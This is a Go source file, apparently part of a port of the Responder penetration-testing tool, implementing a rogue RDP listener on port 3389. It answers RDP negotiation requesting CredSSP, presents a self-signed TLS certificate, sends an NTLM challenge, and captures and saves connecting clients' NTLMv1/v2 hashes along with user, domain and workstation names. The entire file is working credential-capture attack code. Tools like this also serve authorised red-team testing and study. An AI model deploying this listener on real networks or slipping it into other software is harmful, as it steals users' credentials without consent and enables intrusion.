package server

import (
	"crypto/tls"
	"fmt"
	"net"
	"time"

	"go-responder/internal/core"
)

// ServeRDP listens on TCP 3389, negotiates CredSSP (Network Level
// Authentication) and captures the NTLMv1/v2 hash from the CredSSP
// handshake, mirroring Responder's RDP.py.
func ServeRDP(ifaceIP net.IP) {
	addr := fmt.Sprintf("%s:3389", ifaceIP)
	ln, err := net.Listen("tcp4", addr)
	if err != nil {
		core.LogError("RDP listen %s - %v (need root?)", addr, err)
		return
	}
	core.LogInfo("RDP listening on %s:3389 (CredSSP/NLA)", ifaceIP)
	for {
		c, err := ln.Accept()
		if err != nil {
			continue
		}
		go HandleRDP(c)
	}
}

func HandleRDP(c net.Conn) {
	defer c.Close()
	c.SetDeadline(time.Now().Add(30 * time.Second))

	// X.224 Connection Request (TPKT-framed). We don't need to fully parse
	// it - just confirm it looks like RDP and answer with an RDP Negotiation
	// Response selecting CredSSP (protocol = 2), per MS-RDPBCGR 2.2.1.2.
	buf := make([]byte, 4096)
	if _, err := c.Read(buf); err != nil {
		return
	}

	if _, err := c.Write(buildRDPNegoAnswer()); err != nil {
		return
	}

	cert, err := generateSelfSignedCert(core.SessionMachineName)
	if err != nil {
		core.LogError("RDP cert generation failed: %v", err)
		return
	}
	tlsConn := tls.Server(c, tlsConfigWithKeyLog(&tls.Config{
		Certificates: []tls.Certificate{cert},
		MinVersion:   tls.VersionTLS10,
	}))
	tlsConn.SetDeadline(time.Now().Add(30 * time.Second))
	if err := tlsConn.Handshake(); err != nil {
		core.LogVerbose("RDP TLS handshake failed from %s: %v", c.RemoteAddr(), err)
		return
	}

	// CredSSP TSRequest #1: client's NTLM Type1 (Negotiate).
	n, err := tlsConn.Read(buf)
	if err != nil || n == 0 {
		return
	}
	ntlm1 := core.FindNTLMSSP(buf[:n])
	if len(ntlm1) < 12 || core.NTLMMsgType(ntlm1) != 1 {
		return
	}

	challenge := core.GetChallenge()
	ntlmChallenge := core.BuildNTLMChallenge(challenge, core.SessionDomain, core.SessionMachineName)
	resp := buildCredSSPNegoToken(ntlmChallenge)
	if _, err := tlsConn.Write(resp); err != nil {
		return
	}

	// CredSSP TSRequest #2: client's NTLM Type3 (Authenticate).
	n, err = tlsConn.Read(buf)
	if err != nil || n == 0 {
		return
	}
	ntlm3 := core.FindNTLMSSP(buf[:n])
	if len(ntlm3) < 12 || core.NTLMMsgType(ntlm3) != 3 {
		return
	}
	hash, user, domain, ws, ver, err := core.ParseNTLMAuthenticate(ntlm3, challenge)
	if err != nil {
		return
	}
	core.SaveCaptureWithHost("RDP", c.RemoteAddr().String(), user, domain, ws, ver, hash)
}

// buildRDPNegoAnswer builds a TPKT/X.224-framed RDP Negotiation Response
// (MS-RDPBCGR 2.2.1.2.1) selecting PROTOCOL_HYBRID (CredSSP, value 2).
func buildRDPNegoAnswer() []byte {
	negoAnswer := []byte{
		0x02,       // RDP_NEG_RSP
		0x00,       // flags
		0x08, 0x00, // length = 8 (LE)
		0x02, 0x00, 0x00, 0x00, // selectedProtocol = PROTOCOL_HYBRID (CredSSP)
	}

	x224 := []byte{}
	x224 = append(x224, byte(len(negoAnswer)+6)) // length indicator
	x224 = append(x224, 0xd0)                    // CC TPDU code
	x224 = append(x224, 0x00, 0x00)              // dst-ref
	x224 = append(x224, 0x12, 0x34)              // src-ref
	x224 = append(x224, 0x00)                    // class option
	x224 = append(x224, negoAnswer...)

	tpkt := []byte{0x03, 0x00}
	total := len(x224) + 4
	tpkt = append(tpkt, byte(total>>8), byte(total))
	tpkt = append(tpkt, x224...)
	return tpkt
}

// buildCredSSPNegoToken wraps an NTLM message in a minimal CredSSP
// TSRequest { version [0], negoTokens [1] SEQUENCE OF NegoData { negoToken [0] OCTET STRING } }
// (MS-CSSP 2.2.1), reusing the generic BER/DER TLV helpers from snmp.go.
func buildCredSSPNegoToken(ntlmMsg []byte) []byte {
	negoToken := berTLV(0xa0, berOctet(ntlmMsg))
	negoData := berSeq(negoToken)
	negoTokens := berTLV(0xa1, berSeq(negoData))
	version := berTLV(0xa0, berInt(3))
	return berSeq(version, negoTokens)
}
